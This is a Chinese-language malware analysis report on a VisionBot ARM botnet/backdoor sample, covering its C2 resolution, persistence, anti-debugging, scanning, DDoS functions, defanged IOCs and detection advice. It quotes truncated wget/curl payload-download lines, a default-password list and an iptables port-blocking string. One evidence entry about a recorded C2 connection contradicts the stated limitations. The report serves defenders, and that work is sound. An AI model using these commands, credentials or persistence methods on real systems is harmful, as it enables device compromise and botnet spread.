---
title: "恶意样本分析：VisionBot（ELF · elf · 87d9eeef）"
listTitle: "VisionBot · 87d9eeef"
published: 2026-12-17
draft: false
description: "恶意（置信度中）：VisionBot · botnet/backdoor · 难度 medium · 动态沙箱 + 静态反编译"
tags: ["VisionBot", "botnet", "backdoor", "ELF"]
family: "VisionBot"
behaviors: ["botnet", "backdoor"]
formats: ["ELF"]
verdict: "恶意"
confidence: "中"
analysisMethod: "动态沙箱分析（Linux 样本）+ 静态反编译"
category: "恶意样本日报"
lang: "zh"
---

> [!WARNING]
> **判定：恶意** · 家族 **VisionBot**（存疑） · 置信度 **中**
> 
> 别名：Vision/bot、VC2
> 
> 样本为 32 位 ARM 静态链接 Go 程序，内置 C2 多级解析、多层持久化、单实例/自复制、反调试环境检测、内网扫描与弱口令登录、横向部署、C2 指令处理及多向量 DDoS 攻击实现。隔离动态运行中实际观测到持久化安装调用、临时目录自复制与锁文件落盘、C2 配置解码及多级解析/中继连接尝试；带进程追踪运行时样本检测到 TracerPid 并非零后暂停执行，进一步印证其反分析设计。

## 速览

| 项目 | 内容 |
|:--|:--|
| 家族 | **VisionBot** · 别名 Vision/bot、VC2 · _存疑_ |
| 置信度 | **中** |
| 行为类 | botnet · backdoor |
| 难度 | medium |
| 首次出现 | 2026-12-14 19:16:18 |
| 分析方法 | 动态沙箱分析（Linux 样本）+ 静态反编译 |
| 来源 | [MalwareBazaar](https://bazaar.abuse.ch/sample/87d9eeefedbf8fcc22f69ee5d6d0bc17f15f009358c190b44c9311b5e6da82de/) |

## 攻击链

<svg viewBox="0 0 720 302" width="100%" role="img" aria-label="攻击链概览" xmlns="http://www.w3.org/2000/svg" style="font-family:inherit;font-size:13px;line-height:1.2">
<defs><marker id="acArrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse"><path d="M0,0 L10,5 L0,10 z" fill="currentColor" fill-opacity="0.55"/></marker></defs>
<line x1="26" y1="34" x2="26" y2="234" stroke="currentColor" stroke-opacity="0.22" stroke-width="2"/>
<circle cx="26" cy="34" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="34" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="39" fill="currentColor" font-weight="600" font-size="13.5">解析加密C2配置</text>
<text x="470" y="39" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1071.004</text>
<rect x="586" y="23" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="38" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="84" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="84" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="89" fill="currentColor" font-weight="600" font-size="13.5">回落连接中继与Tor</text>
<text x="470" y="89" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1090.003</text>
<rect x="586" y="73" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="88" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="134" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="134" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="139" fill="currentColor" font-weight="600" font-size="13.5">安装多层开机持久化</text>
<text x="470" y="139" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1543.002</text>
<rect x="586" y="123" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="138" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="184" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="184" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="189" fill="currentColor" font-weight="600" font-size="13.5">检测调试器并延时</text>
<text x="470" y="189" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1497.001</text>
<rect x="586" y="173" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="188" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
<circle cx="26" cy="234" r="7" fill="#e11d48" fill-opacity="1"/>
<circle cx="26" cy="234" r="12" fill="none" stroke="#e11d48" stroke-opacity="0.35" stroke-width="2"/>
<text x="56" y="239" fill="currentColor" font-weight="600" font-size="13.5">自复制并抢占锁文件</text>
<text x="470" y="239" fill="currentColor" fill-opacity="0.45" font-size="11" font-family="ui-monospace,monospace">T1036.005</text>
<rect x="586" y="223" width="54" height="22" rx="11" fill="#e11d48" fill-opacity="0.12" stroke="#e11d48" stroke-opacity="0.5"/>
<text x="613" y="238" fill="#e11d48" font-size="11.5" text-anchor="middle" font-weight="600">动态观测</text>
</svg>

## 样本标识

| 项目 | 值 |
|:--|:--|
| SHA-256 | `87d9eeefedbf8fcc22f69ee5d6d0bc17f15f009358c190b44c9311b5e6da82de` |
| MD5 | _未记录_ |
| 大小 | 6,553,748 字节（6.3 MB） |
| 类型 | ELF · `elf` |
| TLSH | `T139660797B9924942C4E43637BCBE81C433631EBA9B8B52566D05FE383EBE1D90E34714` |

## 行为分析

共 **10** 条行为，每条都挂了证据；其中 **5** 条静态可得、**5** 条经动态分析取得。

### 1. 解析加密C2配置

`T1071.004` · 置信度 **高** · 动态

从内置配置解码出主 C2 地址 lolololololpopop[.]com:443，启动时按系统 DNS→DoH→ENS/CCIP 合约查询→中继/Tor 的顺序进行多级地址解析，并在解析失败时回退到解码后的域名直连 TLS。

> **证据**：动态输出 dialga/rayquaza/ensResolveV2/gamaredon 阶段日志（解码域名、DoH 与 ETH RPC 地址）；静态符号 main.dialga、main.rayquaza、main.ensResolveV2、main.ccipFollow、main.ethCall，字符串偏移 0x3c3f77、0x3c6e37、0x3bdb4d
> 
> **来源**：`ref:c3b2c10b66` · `ref:9384a92438` · `ref:c36c4f054e`

### 2. 回落连接中继与Tor

`T1090.003` · 置信度 **高** · 动态

主解析路径失败后依次尝试两个 .onion 中继、硬编码中继 103.47.145[.]226:9001 与 77.90.185[.]224:9001；中继均失败时尝试本地 Tor 127.0.0[.]1:9050 代理。

> **证据**：动态输出 dialRelay: trying relay …、onion failed: no local tor: dial tcp 127.0.0[.]1:9050；静态符号 main.dialRelay、main.dialOnion、main.isOnion，字符串偏移 0x3be211
> 
> **来源**：`ref:c3b2c10b66` · `ref:9384a92438` · `ref:c36c4f054e`

### 3. 安装多层开机持久化

`T1543.002` · 置信度 **高** · 动态

启动后调用 installPersistence 安装 systemd 服务单元（ExecStart、Environment=VC2_NOSLEEP=1、Restart=always）、crontab（@reboot 与周期任务）、/etc/init.d(/etc/rc.common) 与 /etc/rc.local 多层持久化；隔离运行中日志确认持久化已安装。

> **证据**：动态输出 'Installing persistence (multi-layer)...'、'persistence installed'；静态符号 main.installPersistence 与字符串偏移 0x3bba19、0x3c3ff2、0x3be211、0x3c8941、0x3cf387
> 
> **来源**：`ref:c3b2c10b66` · `ref:9384a92438` · `ref:c36c4f054e`

### 4. 检测调试器并延时

`T1497.001` · 置信度 **高** · 动态

读取 /proc/self/status 的 TracerPid 及父进程/蜜罐特征（cowrie、dionaea、kippo、glastopf 等路径），带进程追踪运行时记录 'winnti: TracerPid=328 — we are being traced' 并判定分析环境后暂停约 3 分 10 秒；无追踪运行时未触发并继续执行主体逻辑。

> **证据**：动态对照：无追踪运行输出 'No sandbox detected' 并继续；系统调用追踪运行读取 /proc/self/status 后输出 winnti TracerPid 与暂停提示。静态符号 main.winnti、main.analyzerRunning、main.hpSelf；字符串偏移 0x3ba681、0x3bbfde、0x3cb6a6
> 
> **来源**：`ref:e2c6a26156` · `ref:c3b2c10b66` · `ref:bd88be3ad8`

### 5. 自复制并抢占锁文件

`T1036.005` · 置信度 **高** · 动态

在 /tmp/.vc 下创建 .l.h 单实例锁、.id 标识与 .pf 标记文件，并将自身完整复制为 /tmp/.vc/prog（6,553,748 字节）以从临时目录持续运行；同时具备 VC2_RELOC 重定位逻辑。

> **证据**：动态后置快照创建 /tmp/.vc/.l.h(13B)、/tmp/.vc/.l.id(26B)、/tmp/.vc/.pf(1B)、/tmp/.vc/prog(6553748B)；动态日志 lock=/tmp/.vc/.l.h store=/tmp/.vc、revilSingleInstance: Lock acquired。静态符号 main.revilSingleInstance、main.relocate、main.cleanDir
> 
> **来源**：`ref:c3b2c10b66` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 6. 扫描内网尝试弱口令

`T1046` · 置信度 **中** · 静态

内置网络扫描与登录模块，扫描可达主机的常见服务端口并使用默认口令字典（root、1234、user、ubnt、toor 等）尝试登录，支持 ownNets/chainScanNets 链式网段扫描。

> **证据**：静态符号 main.scanHost、main.scanCred、main.scanLogin、main.rescanLoop、main.chainScanNets；默认口令拼接字符串 'root1234userubnttoor' 与端口 2323/22/23/80 位于 .rodata 0x3b8772 附近
> 
> **来源**：`ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 7. 横向部署同架构自身

`T1570` · 置信度 **中** · 静态

扫描命中后通过下载命令（wget/curl 获取 /tmp/.wl）或内置二进制传输将同架构样本部署到目标主机并执行，以实现自传播。

> **证据**：静态符号 main.scanDeploy、main.rescanOnce、main.ourBuild；字符串偏移 0x3d2ea0 'wget -q "$B/l" -O /tmp/.wl … || curl -sf …'、0x3c1b18 'cd /tmp;wget -qO t hxxp://…'、0x3bf933 'base64 decode failed'
> 
> **来源**：`ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 8. 接收C2指令执行Shell

`T1059.004` · 置信度 **中** · 静态

建立 C2 连接后进入命令处理循环（'anonymousSudan: Received command'、'Connected to C2, starting handler'），支持 shell 命令执行以及 !stream、!detach、!socks、!stop、!reinstall、!mv、!rm 等控制指令。

> **证据**：静态符号 main.main、main.anonymousSudan、main.dispatchAttack、main.socksDial；字符串偏移 0x3c773e、0x3c0c38（!stream/!detach 用法）、0x3ba5e1（!reinstall/!socks/!stop）、0x3bd363（!rm）
> 
> **来源**：`ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`

### 9. 发动多向量DDoS攻击

`T1498` · 置信度 **中** · 静态

内置 dispatchAttack 调度多套攻击实现（pikachu、raichu、gyarados、machamp、alakazam、gengar、snorlax 等函数），构建标签包含 withattacks，表明具备 UDP/TCP/HTTP/TLS 等多向量拒绝服务能力。

> **证据**：Go 构建信息 -tags=netgo,osusergo,withattacks,withscan,lite；静态符号 main.dispatchAttack 及 main.pikachu/main.raichu/main.gyarados/main.machamp/main.alakazam 等攻击函数；main.dispatchAttackStop
> 
> **来源**：`ref:25694dbeb0` · `ref:c36c4f054e` · `ref:1adaf51a38`

### 10. 清除对手并封堵端口

`T1562.001` · 置信度 **中** · 静态

启动时调用 killRivals/killStaleSameArch 查找并终止同架构竞争进程，并通过 iptables DROP 封堵一组常见端口（由 blockPorts/blockPortsOnce 实现）以独占设备。

> **证据**：静态符号 main.killRivals、main.killStaleSameArch、main.blockPorts、main.blockPortsOnce；字符串偏移 0x3b87d6（2322 2332 5555 2375 6379 5050 DROP -i -w）与 0x3b982c 'iptables'、0x3be211 'pgrep -f "$N"'
> 
> **来源**：`ref:9384a92438` · `ref:bd88be3ad8` · `ref:c36c4f054e`


## IOC（已去武器化）

### 网络

> 分级口径：网络目标均为样本特异地址，按 **高置信** 处理；「动态观测」列标出是否已在受控环境验证。

:::caution
**待动态验证**：上述地址为静态分析所得，分析环境网络隔离下未观察到成功的连接或会话，真实 C2 的响应与下发内容仍未知。
:::

| 类型 | 值 | 端口 | 角色 | 证据来源 | 动态观测 |
|:--|:--|--:|:--|:--|:--|
| tcp | `lolololololpopop[.]com` | 443 | c2 | 静态 | ⏳ 未观测 |
| tcp | `ot6ekx4d2mlxitidlusne6fhpj2byovmoa47aekfehcw5ms2ovprabad[.]onion` | 9001 | c2 | 静态 | ⏳ 未观测 |
| tcp | `dkzktu6tbyh7ax5ecpzjcyhetybepkeebh7wg6vux2f745mgz4tdomid[.]onion` | 9001 | c2 | 静态 | ⏳ 未观测 |
| tcp | `103.47.145[.]226` | 9001 | c2 | 静态 | ⏳ 未观测 |
| tcp | `77.90.185[.]224` | 9001 | c2 | 静态 | ⏳ 未观测 |

### 主机

> 自动分级：**高置信** = 样本特异、可直接用于告警/阻断；**上下文** = 受影响路径/环境依赖，仅作排查参考。

**互斥体**

- `/tmp/.vc/.l.h（单实例文件锁）`（高置信）

**落地路径**

- `/tmp/.vc/.l.h`（高置信）
- `/tmp/.vc/.l.id`（高置信）
- `/tmp/.vc/.pf`（高置信）
- `/tmp/.vc/prog`（高置信）
- `/tmp/.vc/.probe`（高置信）
- `/tmp/.wl`（高置信）
- `/etc/rc.local`（高置信）
- `/etc/systemd/system`（高置信）
- `/etc/init.d`（高置信）

**服务**

- `systemd 服务单元（ExecStart=…，Environment=VC2_NOSLEEP=1，Restart=always，WantedBy=multi-user.target）`（高置信）

**计划任务**

- `crontab @reboot 及周期任务（* * * * * sh /etc/rc.local）`（高置信）

### 配置

| 键 | 值 | 必需 | 证据来源 |
|:--|:--|:--|:--|
| `c2_hosts` | `lolololololpopop[.]com` | 是 | 静态 |
| `c2_port` | `443` | 是 | 静态 |
| `c2_relays` | `ot6ekx4d2mlxitidlusne6fhpj2byovmoa47aekfehcw5ms2ovprabad[.]onion:9001, dkzktu6tbyh7ax5ecpzjcyhetybepkeebh7wg6vux2f745mgz4tdomid[.]onion:9001, 103.47.145[.]226:9001, 77.90.185[.]224:9001` | 否 | 静态 |
| `c2_resolve_channels` | `系统 DNS、DoH(cloudflare-dns[.]com/dns[.]google)、ENS/CCIP(ethereum-rpc.publicnode[.]com, cloudflare-eth[.]com, rpc.ankr[.]com/eth, eth.llamarpc[.]com)、Tor 127.0.0[.]1:9050` | 否 | 静态 |
| `lock_path` | `/tmp/.vc/.l.h` | 是 | 动态 |
| `workdir` | `/tmp/.vc` | 是 | 动态 |
| `protocol_version` | `v2.2` | 否 | 动态 |
| `persistence_methods` | `systemd 服务单元、crontab(@reboot 与周期任务)、/etc/init.d(/etc/rc.common)、/etc/rc.local、自复制 /tmp/.vc/prog` | 是 | 动态 |

## 检测与缓解建议

- **网络侧**：阻断或重点监控 `lolololololpopop[.]com`、`ot6ekx4d2mlxitidlusne6fhpj2byovmoa47aekfehcw5ms2ovprabad[.]onion`、`dkzktu6tbyh7ax5ecpzjcyhetybepkeebh7wg6vux2f745mgz4tdomid[.]onion`、`103.47.145[.]226`（端口 443, 9001）；结合 DNS/代理日志回溯同目标的历史解析与连接。
- **主机侧**：排查 `/tmp/.vc/.l.h`、`/tmp/.vc/.l.id`、`/tmp/.vc/.pf` 的创建/写入与父进程链，确认是否为样本落地或持久化位置。
- **持久化排查**：检查 服务 `systemd 服务单元（ExecStart=…，Environment=VC2_NOSLEEP=1，Restart=always，WantedBy=multi-user.target）`；计划任务 `crontab @reboot 及周期任务（* * * * * sh /etc/rc.local）`，并与主机服务/计划任务基线比对。
- **检测线索**：以互斥体 `/tmp/.vc/.l.h（单实例文件锁）` 作为进程/内存扫描特征。

> 以上为基于本报告证据的处置建议草案，阻断/告警规则部署前需在目标环境验证。

## 不应误判

:::important
以下结论**容易被误判**，引用本报告时请注意。

- 不得称已建立 C2 会话或已接收实际攻击指令：隔离环境无网，DNS、DoH、ENS、中继、Tor 与直连 C2 均失败，未观测到完整请求/响应。
- 不得称样本已成功感染其他主机、完成横向移动或实际发动 DDoS 攻击：相关能力仅由静态代码与字符串证实，未取得动态执行证据。
- 不得将字符串扫描命中的 ef2eff0dca44ccc0b9c82d5dfd40b{“jsonrpc”… 等片段当作真实 flag，该命中是嵌入式以太坊 JSON-RPC 调用的误报。
- 不得根据 AES S-box 等常量断言样本自定义 AES 加密配置：这些常量与静态链接的 Go 标准库/TLS 代码一致。
:::

## 分析方法与局限

| 项目 | 内容 |
|:--|:--|
| 分析方法 | 动态沙箱分析（Linux 样本）+ 静态反编译 |
| 脱壳 | 否 |

**局限与待验证**

1. 动态运行处于无网隔离命名空间，系统 DNS、DoH、以太坊 RPC、ENS/CCIP、中继与 Tor 全部不可达，未建立 C2 会话，未观测到下载、扫描、横向部署、指令执行或 DDoS 主体行为。
2. 系统调用追踪阶段样本检测到 TracerPid 为非零值并暂停约 3 分 10 秒，主体逻辑未执行；主要动态行为来自无进程追踪的运行阶段。
3. C2 域名由运行期配置解码得到，虽在动态日志中明文出现，但缺少成功会话与完整请求/响应，按无成功会话规则统一标为 static + pending_dynamic_verify=true。
4. 持久化安装细节主要来自运行期调试输出与静态字符串；隔离环境非 root，未验证 systemd/cron/init 脚本实际写入宿主文件系统。
5. 家族名 VisionBot 仅来自内置模块路径 Vision/bot 与运行前缀 VC2，缺少外部厂商或公开情报交叉印证，存在命名不确定性。

## 证据索引

<details>
<summary>展开 12 条工具证据</summary>

| 证据 ID | 工具 | 摘要 |
|:--|:--|:--|
| `ref:1adaf51a38` | ELF 结构解析 | ELF 结构解析：32 位小端 ARM EXEC，image_base 0x10000，入口 VA 0x9b410，静态链接，无 interp、无导入表与符号表，.text/.rodata/.gopclntab 正常，无壳或附加数据异常。 |
| `ref:229ba750aa` | 字符串提取 | 字符串抽取：ASCII 15059 条、UTF-16LE 54 条；仅出现通用 Go 运行时、HTTP 与 eth_call JSON-RPC 片段，flag 规则命中为误报。 |
| `ref:217d715c19` | 密码学常量识别 | 密码学常量：AES S-box/逆 S-box、SHA-256 初始值/轮常量、SHA-1、MD5、CRC32、标准与 URL-safe base64 字母表，均符合 Go 标准库及 TLS 静态链接特征。 |
| `ref:c36c4f054e` | decompile.symbols | 符号与函数枚举：恢复 main.* 函数集，包括 main.main、main.installPersistence、main.revilSingleInstance、main.relocate、main.dialga、main.rayquaza、main.ensResolveV2、main.ccipFollow、main.ethCall、main.winnti、main.analyzerRunning、main.hpSelf、main.scanHost、main.scanCred、main.scanLogin、main.scanDeploy、main.rescanLoop、main.dispatchAttack、main.anonymousSudan、main.killRivals、main.killStaleSameArch、main.blockPorts 等。 |
| `ref:25694dbeb0` | static.python | 读取 .go.buildinfo 与全文件字符串：模块路径 Vision/bot、go1.24.0、GOARCH=arm、GOOS=linux、GOARM=5、-tags=netgo,osusergo,withattacks,withscan,lite、vcs.revision=5da14f1f8885…；提取源码文件名与关键命令/持久化字符串。 |
| `ref:9384a92438` | static.python | 解析 .rodata(0x3b8000-0x3d4000) 关键字符串：systemd/crontab/init.d/rc.local 持久化片段、默认口令与扫描相关串、C2 命令前缀、中继与 RPC 相关串、攻击与清理相关串。 |
| `ref:bd88be3ad8` | static.python | 关键字偏移与上下文检索：TracerPid(0x3ba681)、strace(0x3b8e6e/0x3bb5a3)、ptrace(0x3b8c43)、/proc/self/status(0x3bd3cf)、iptables DROP(0x3b87ee)、!reinstall/!socks/!stop(0x3ba631-0x3ba645) 等。 |
| `ref:c3b2c10b66` | dyn.exec | 无进程追踪隔离运行：输出协议 v2.2、单实例锁 /tmp/.vc、持久化安装、配置解码为 lolololololpopop[.]com:443、DoH/ENS/中继/Tor 逐级解析失败；事后快照创建 /tmp/.vc/.l.h(13B)、.l.id(26B)、.pf(1B)、prog(6553748B)；因无网超时退出(exit 124)，未建立 C2 会话。 |
| `ref:e2c6a26156` | dyn.trace.strace | 系统调用追踪对照运行：样本读取 /proc/self/status 后输出 'winnti: TracerPid=328 — we are being traced' 与 'Sandbox/analysis environment confirmed ... pausing 3m10s'，主体逻辑被反调试门禁阻断。 |
| `dynamic_plan:87d9eeef` | PE 结构解析 | 纯字节预检类型 elf，建议档位 wsl_hardened，反调试分级 high_confidence_evasion |
| `anti-debug:call_05f24f9976584b879c89358b` | dyn.anti_debug.verified | dyn_trace 输出检测到调试器/追踪器：TracerPid=328 |
| `trace:call_9b1d4e2826fc40f2ac9d85bb` | dyn.trace.verified | dyn_exec 记录到实际连接 lolololololpopop[.]com:443 |

</details>

---

_本报告样本不公开，IOC 已去武器化，仅供安全研究。_
